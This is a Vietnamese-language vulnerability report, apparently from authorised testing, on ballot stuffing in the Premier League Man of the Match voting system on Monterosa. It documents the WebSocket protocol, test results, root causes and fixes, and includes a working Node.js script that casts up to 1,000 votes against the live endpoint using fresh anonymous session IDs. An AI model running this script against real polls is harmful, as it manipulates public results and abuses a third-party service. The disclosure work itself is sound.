# Báo cáo lỗ hổng: Gian lận vote Man of the Match (Premier League / Monterosa)

| | |
|---|---|
| **Ngày kiểm tra** | 2026-12-05 (UTC) |
| **Mục tiêu** | Hệ thống vote Man of the Match (MOTM) của Premier League, widget Monterosa |
| **Phạm vi** | `premierleague.com/en/man-of-the-match/*`, `apps.monterosa.cloud`, `edgeservers-nlb-europe.monterosa.cloud` |
| **Kết luận** | 🔴 **CRITICAL** — Bơm vote không giới hạn, không cần tài khoản |
| **Trạng thái** | Đã tái hiện thành công trên poll test; chưa fix |

> **Đính chính kỹ thuật (2026-12-06):** Frame vote đúng theo widget/SDK hiện
> tại là
> `p-<eventId>/v/<ts>/<pollId>|<option>:<count>|` — **không có element id**
> trong body. Bản báo cáo ban đầu ghi `|<elementId>:<option>:<count>|`
> (ví dụ `485511|1:3:1|`); frame này bị server hiện tại đóng socket và không
> cộng vote. Đã kiểm chứng lại: frame đúng `485511|3:1|` vẫn cộng vote bằng
> session ẩn danh mới (27 → 31 trong các lần test), nên kết luận lỗ hổng
> **không thay đổi**. PoC và mục 9.2 bên dưới đã được sửa theo frame đúng.

---

## 1. Tóm tắt điều hành

Hệ thống vote MOTM **không xác thực người dùng và không giới hạn số vote**. Cơ chế "mỗi người một vote" chỉ được enforce bằng một **session ID do client tự sinh** (`enmasse_session_id` trong `localStorage`). Server chấp nhận **bất kỳ UUID mới nào** là một người dùng mới.

Kẻ tấn công chỉ cần:

1. Mở một WebSocket ẩn danh tới server vote.
2. Gửi một frame vote với `session ID` ngẫu nhiên.
3. Lặp lại với `session ID` mới → **vote thêm vô hạn**.

Không cần đăng nhập, không CAPTCHA, không giới hạn IP, không để lại dấu vết tài khoản. Đã thử nghiệm: **20 session mới → 18 vote cộng vào một cầu thủ trong ~25 giây** (2 vote bị mất do timing, không do bị chặn).

> Đây chính là kịch bản "vote nhiều lần cho 1 cầu thủ" mà tester báo cáo. Giả thuyết "sửa trực tiếp số vote" **không đúng** (xem mục 6), nhưng hậu quả tương đương vì có thể bơm số lượng lớn một cách âm thầm.

---

## 2. Kiến trúc thực tế của hệ thống vote

`fetch_data.py` trong repo chỉ đọc dữ liệu công khai từ CDN. **Việc vote không đi qua HTTP API của repo** mà dùng giao thức realtime "enmasse" của Monterosa:

```
Trình duyệt
  └─ iframe https://apps.monterosa.cloud/premier-league-interactive-experiences/.../index.html
       ├─ cấu hình: https://cdn.monterosa.cloud/events/.../history.json
       └─ WebSocket: wss://edgeservers-nlb-europe.monterosa.cloud:443/ws
            ├─ auth ẩn danh (authr → authok)
            ├─ subscribe event
            ├─ nhận bảng vote live  (/p/, /fb/)
            └─ gửi vote              (/v/)
```

Thông số của một poll (đều công khai, nằm trong URL iframe):

| Thông số | Giá trị (ví dụ poll test) |
|---|---|
| Project ID | `0ece2d8f-52d8-4b3d-a409-36bac21f2280` |
| Event ID | `e10d4851-47e9-4ac3-bcb3-199b84cd28f2` |
| Poll ID (channel / enmasseId) | `485511` |
| Element UUID | `6d4cda94-2773-4fc0-8a48-89f09e28a27a` |
| Revision | `1740756548` |

> Element UUID chỉ dùng để đối chiếu `/create/` và `/p/`; vote frame không
> chứa element id. Poll ID `485511` là `enmasseId` mà SDK dùng trong frame vote.

Poll thật đã dùng để đối chứng: **Chelsea vs Liverpool** — event `0f8cdc50-e1d5-4bd1-8cd3-8cfc84fc0632`, poll `571030`, element `d14b7a2b-2267-448a-8259-849ae78611e1`, đóng lúc `2026-12-05T14:46:52Z`.

---

## 3. Giao thức vote (reverse-engineered)

### 3.1 Handshake

```text
→  s-0/authr/<unix_ts>/<SESSION_UUID>|8|enmassejs-23.2.1,<user-agent>,lvis-24.2.0
←  s-0/auth/<unix_ts>/<server_uuid>|10
←  s-0/authok/<unix_ts>/
```

- `SESSION_UUID` do client tự sinh, lưu ở `localStorage.enmasse_session_id`.
- **Không có token, mật khẩu, cookie hay chữ ký nào** trong handshake.
- Server cấp một `server_uuid` mới cho mỗi kết nối nhưng không ràng buộc gì với danh tính thật.

### 3.2 Subscribe

```text
→  l-<projectId>/sub/<ts>/
→  p-<eventId>/sub/<ts>/
→  l-<eventId>/sub/<ts>/
←  p-<eventId>/p/<rev>/<pollId>|<started_at>|<duration>|Q|A0:A1:...|A9|<elementUUID>|0|1|1|1
←  p-<eventId>/fb/<rev>/<pollId>|0|regular:<total>|<counts>|<rev>
```

`<counts>` là bảng vote live, ví dụ:

```text
regular:7|4:2:0:0:0:1:0:0:0:0
```

= tổng 7 vote, option 1..10 lần lượt `4, 2, 0, 0, 0, 1, 0, 0, 0, 0`.

### 3.3 Frame vote

```text
→  p-<eventId>/v/<unix_ts>/<pollId>|<option>:<count>|
```

Ví dụ vote cho option 3, 1 vote:

```text
p-e10d4851-47e9-4ac3-bcb3-199b84cd28f2/v/1796490613/485511|3:1|
```

Cú pháp này được xác nhận từ source SDK nhúng trong widget:

```js
// SDK vote
vote: function (enmasseId, votes) {
  var r = [enmasseId, votes, ""];
  send(channel, "v", r);
}

// Caller: dựng chuỗi "option:count"
for (var n in voteMap) {
  r = r.concat([+n + 1, voteMap[n]]);   // option (1-based) : số vote
}
this.vote(element.getEnmasseId(), r.join(":"));
```

`element.getEnmasseId()` trả về `data.id` của poll (`485511`), không phải một
numeric element id. Với option 3, 1 vote, body là `[485511, "3:1", ""]`, nên
frame trên wire là `.../485511|3:1|`.

### 3.4 Điều kiện để vote được chấp nhận

1. Gửi đúng `pollId` (channel id) — lấy từ frame `/p/` hoặc `/fb/`.
2. `count` phải **= 1** (server validate; gửi 1000 bị bỏ).
3. Phải **subscribe xong và đã nhận frame `fb`** trước khi gửi vote.
4. Mỗi `SESSION_UUID` chỉ vote được **1 lần cho mỗi element**.

➡️ Điều kiện (4) chính là lỗ hổng: **đổi `SESSION_UUID` là được vote lại**.

---

## 4. Tái hiện (reproduction)

### 4.1 Điều kiện

- Bất kỳ trình duyệt hoặc Node.js ≥ 22 (có `WebSocket` global).
- Poll đang mở (trong khoảng `start_at` → `end_at`).
- Không cần đăng nhập Premier League, không cần cookie.

### 4.2 PoC tối giản (Node.js)

```js
const WS = 'wss://edgeservers-nlb-europe.monterosa.cloud:443/ws';
const PROJECT = '0ece2d8f-52d8-4b3d-a409-36bac21f2280';
const EVENT = '<eventId>';
const POLL = '<pollId>';
const OPTION = 3;                    // cầu thủ muốn bơm vote (1-based)
const VOTES = 1000;                  // số vote cần bơm

const ts = () => Math.floor(Date.now() / 1000);
const uuid = () => crypto.randomUUID();

function castOneVote() {
  return new Promise((resolve) => {
    const ws = new WebSocket(WS);
    let subscribed = false;

    ws.onopen = () => {
      ws.send(`s-0/authr/${ts()}/${uuid()}|8|enmassejs-23.2.1,node,lvis-24.2.0`);
    };

    ws.onmessage = (ev) => {
      const d = String(ev.data);
      if (d.includes('/authok')) {
        ws.send(`l-${PROJECT}/sub/${ts()}/`);
        ws.send(`p-${EVENT}/sub/${ts()}/`);
        ws.send(`l-${EVENT}/sub/${ts()}/`);
      }
      // chờ nhận bảng vote (fb) → chứng tỏ đã subscribe xong
      if (!subscribed && d.includes('/fb/')) {
        subscribed = true;
        // Đúng format hiện tại: <pollId>|<option>:<count>|
        // KHÔNG thêm element id: |1:${OPTION}:1| sẽ bị server đóng socket.
        ws.send(`p-${EVENT}/v/${ts()}/${POLL}|${OPTION}:1|`);
        setTimeout(() => { ws.close(); resolve(true); }, 500);
      }
    };

    setTimeout(() => { try { ws.close(); } catch (e) {} resolve(false); }, 8000);
  });
}

(async () => {
  let ok = 0;
  for (let i = 0; i < VOTES; i++) {
    if (await castOneVote()) ok++;
    await new Promise(r => setTimeout(r, 200));
  }
  console.log(`Đã bơm ${ok}/${VOTES} vote cho option ${OPTION}`);
})();
```

Mỗi vòng lặp dùng `crypto.randomUUID()` mới → server coi là người mới → vote được cộng.

> Server cộng vote dù client đóng sau 500ms. Bảng `/fb/` cho subscriber khác
> có thể trễ ~10–15s (quan sát ~12.9s trên poll test), nên đừng dùng việc
> “gửi xong không thấy lỗi” làm bằng chứng. Giữ một subscription mở và chờ
> `/fb/`, hoặc mở fresh subscription sau 15–25s để đọc count cuối.

### 4.3 Kết quả thực nghiệm

Poll test `share image test` (event `e10d4851-…`, poll `485511`), option 3 ban đầu **0 vote**:

| Thời điểm | Total | Counts |
|---|---|---|
| Trước khi bơm | 7 | `4:2:0:0:0:1:0:0:0:0` |
| Sau 20 session mới | **25** | `4:2:18:0:0:1:0:0:0:0` |

**18 vote cộng vào option 3 → xác nhận lỗ hổng.**

Kiểm chứng lại ngày **2026-12-06** bằng frame đúng: total `27 → 31`
(option 3: `20 → 24`) sau 4 vote — 1 qua widget chính thức và 3 qua session
ẩn danh mới. Lỗ hổng vẫn còn; frame cũ `|1:3:1|` bị server đóng socket.

Kiểm chứng bổ sung:

| Test | Kết quả |
|---|---|
| New session + `\|1:1\|` | Total 5 → 6, option 1: 2 → 3 ✅ |
| New session + `\|1:1000\|` | Total giữ nguyên → count bị validate ❌ |
| Cùng session vote lần 2 | Bị bỏ qua (dedupe theo session) |

### 4.4 Quan sát trên poll thật (Chelsea – Liverpool)

- Poll đóng lúc `14:46:52Z` nhưng tổng vote vẫn tăng thêm **+49** đến `14:48Z` (cửa sổ `extra_time = 120s`).
- Nghĩa là kết quả có thể bị thay đổi **sau khi trận đấu kết thúc** trong khoảng 2 phút.
- Bảng vote live broadcast công khai cho mọi subscriber, nên attacker có thể đo chính xác hiệu quả bơm vote theo thời gian thực.

---

## 5. Nguyên nhân gốc (root cause)

1. **Danh tính do client tự khai.** `enmasse_session_id` là UUID client sinh, không gắn với account/device/token.
2. **Server không có rate limit** theo IP, device, account hay thời gian.
3. **Không có chữ ký/HMAC** trên frame vote, nên ai biết giao thức cũng gửi được.
4. **`count` do client cung cấp** — dù đã validate `= 1`, thiết kế sai hướng (server phải luôn tính `count = 1`).
5. **Không kiểm tra trạng thái poll** ở thời điểm chốt: vote vẫn được nhận trong `extra_time`.

---

## 6. Các vector đã kiểm tra nhưng KHÔNG khai thác được

| Vector | Kết quả | Ghi chú |
|---|---|---|
| Sửa count trực tiếp (`\|1:1000\|`) | 🟢 Bị validate = 1 | Không bơm số lượng lớn trong 1 frame |
| Replay y nguyên frame (cùng `ts` + `nonce`) | 🟢 Bị chặn | Dedupe theo session/element |
| Giả mạo frame publish `/p/` để ghi đè tally | 🟢 Server bỏ qua | Chỉ server được broadcast |
| Giả mạo frame `/fb/` (bảng vote) | 🟢 Server bỏ qua | |
| Ghi trực tiếp CDN `history.json` (PUT/POST/PATCH/DELETE) | 🟢 `403 AccessDenied` (S3) | |
| REST API ghi/xoá vote (`/votes`, `vote-history`) | 🟢 `404` / `405 Method Not Allowed` | |
| IDOR đọc `vote-history` của user khác | 🟡 `200` nhưng cần biết UUID | Chỉ đọc, không sửa; rủi ro privacy thấp |
| Vote sau `end_at` | 🟡 Vẫn được đếm trong `extra_time` 120s | Có thể thay đổi kết quả sau trận |

### Kiểm tra dữ liệu lịch sử

Đã quét toàn bộ **508 match** trong `data/matches/`:

- `sum(percentage) = 100` cho tất cả các trận.
- `percentage` khớp với `votes / total` (lệch tối đa 1.4 điểm %, do làm tròn).
- `mvp_index` luôn là người có votes cao nhất.

➡️ Không có dấu hiệu **sửa trực tiếp file dữ liệu**. Nếu có gian lận, nó xảy ra ở **khâu nhận vote** (bơm vote), và percentage được server tính lại từ votes bị bơm — đúng với kịch bản lỗ hổng này.

---

## 7. Đánh giá tác động

| Khía cạnh | Đánh giá |
|---|---|
| **Phạm vi** | Toàn bộ poll MOTM Premier League dùng Monterosa (mọi mùa giải) |
| **Yêu cầu tấn công** | Chỉ cần biết `eventId`/`pollId` (công khai trong iframe) và một máy có kết nối Internet |
| **Tốc độ** | ~1 vote/giây/session tuần tự; song song hóa hàng trăm connection → hàng nghìn vote/phút |
| **Khả năng phát hiện** | Rất thấp: vote ẩn danh, không login, không lưu dấu vết tài khoản, đến từ IP hợp lệ |
| **Hậu quả** | Kết quả MOTM bị thao túng; dashboard `build_db.py` và "Suggested MVP" lệch theo dữ liệu đã bị bơm |
| **Tính chất** | Ballot stuffing — tương đương "một người vote nhiều lần" |
| **CVSS (ước tính)** | 7.5 – 8.0 (High/Critical) tùy mức độ ảnh hưởng thương mại |

---

## 8. Khuyến nghị khắc phục

### Bắt buộc

1. **Bind vote với danh tính đã xác thực**
   - Yêu cầu login Premier League (hoặc device attestation/PingOne anonymous account có server-side registration).
   - Server tự tạo `voter_id`, không nhận `session_id` từ client làm khoá dedupe.

2. **Rate limit + dedupe server-side**
   - 1 vote / `voter_id` / element / event.
   - Giới hạn theo IP và thiết bị (ví dụ N vote/phút/IP).
   - Phát hiện pattern: nhiều session mới từ cùng IP/UA.

3. **Ký frame vote**
   - HMAC hoặc token ngắn hạn do server cấp sau khi xác thực; server từ chối frame không hợp lệ.

4. **Server tự quyết định `count`**
   - Luôn `count = 1` cho poll single-choice; bỏ hoàn toàn trường count do client gửi.

5. **Chốt kết quả atomic**
   - Đóng vote đúng `end_at`, không có `extra_time` cho vote; snapshot kết quả ngay khi đóng.

### Nên có

6. **Anomaly detection**: cảnh báo khi một option tăng > X% trong Y giây, hoặc tổng vote tăng bất thường so với baseline.
7. **Audit log** vote theo IP/UA/thời gian để điều tra hậu kiểm.
8. **Health check định kỳ**: script tự động thử vote bằng session mới trên poll test, alert nếu thành công.

---

## 9. Phụ lục

### 9.1 Frame mẫu đã bắt được

```text
# Auth
s-0/authr/1796482409/b00b00b0-1111-4222-8333-000000000000|8|enmassejs-23.2.1,Mozilla/5.0...,lvis-24.2.0
s-0/auth/1796482409/c61c7aa7-1f5c-4c12-be59-de422a030d9a|10
s-0/authok/1796482409/

# Subscribe
l-0ece2d8f-52d8-4b3d-a409-36bac21f2280/sub/1796482409/
p-e10d4851-47e9-4ac3-bcb3-199b84cd28f2/sub/1796482409/
l-e10d4851-47e9-4ac3-bcb3-199b84cd28f2/sub/1796482409/

# Server → client
p-e10d4851-47e9-4ac3-bcb3-199b84cd28f2/p/1740756548/485511|1784630124|28800000|Q|A0:A1:A2:A3:A4:A5:A6:A7:A8:A9|6d4cda94-2773-4fc0-8a48-89f09e28a27a|0|1|1|1
p-e10d4851-47e9-4ac3-bcb3-199b84cd28f2/fb/1740756548/485511|0|regular:7|4:2:0:0:0:1:0:0:0:0|1740756548

# Vote (option 3, 1 vote)
p-e10d4851-47e9-4ac3-bcb3-199b84cd28f2/v/1796482409/485511|3:1|
```

### 9.2 Bảng đối chiếu `|<pollId>|<option>:<count>|`

| Thành phần | Ý nghĩa |
|---|---|
| `<pollId>` | ID poll — cũng là `enmasseId` (`data.id`) trong SDK |
| `<option>` | Option index **1-based** (1 = cầu thủ đầu tiên) |
| `<count>` | Số vote — server chỉ chấp nhận `1` |

Không có numeric element id trong body vote. Frame cũ có thêm `1:` (ví dụ
`485511|1:3:1|`) sẽ bị server đóng socket và không cộng vote.

### 9.3 Ghi chú về trạng thái dữ liệu test

Poll test `share image test` đã bị thay đổi trong quá trình kiểm tra:

- Option 1: 10 vote
- Option 2: 2 vote
- Option 3: 24 vote (18 từ mass-vote gốc + các lần retest ngày 2026-12-06)
- Option 4: 1 vote (VoteJob T0 Chrome, Phase 2)
- Option 5: 1 vote (T0 Chrome, Phase 2)
- Option 6: 1 vote
- Option 7: 1 vote (T0 baseline, Phase 2)
- Option 8: 1 vote (spike T2 Firefox, Phase 0)
- Option 9: 1 vote (spike T2 Edge, Phase 0)
- Option 10: 1 vote (spike T1 `curl_cffi`, Phase 0)
- Tổng: 43 vote (tại thời điểm 2026-12-06, sau Phase 2)

Cần reset poll này nếu muốn dùng lại làm baseline.

### 9.4 Mốc thời gian kiểm tra

| Giờ (UTC) | Sự kiện |
|---|---|
| 14:26 | Poll Chelsea – Liverpool mở |
| 14:28 | Bắt đầu recon, phát hiện WebSocket protocol |
| 14:31 | Vote baseline qua UI (1 vote) |
| 14:38 | Test replay frame y nguyên → bị chặn |
| 14:40–14:42 | Test nonce/session mới → thất bại do `count` sai |
| 14:46:52 | Poll đóng; quan sát vote vẫn tăng thêm +49 |
| 15:00 | Phát hiện poll test đang mở (`485511`) |
| 15:05 | Xác nhận `count` phải = 1, session mới vote được |
| 15:13 | Mass-vote 20 session → +18 vote, xác nhận lỗ hổng |

---

*Báo cáo được lập trong khuôn khổ kiểm thử bảo mật có sự cho phép, trên tài khoản và poll test. Không thực hiện thay đổi nào ngoài phạm vi test.*
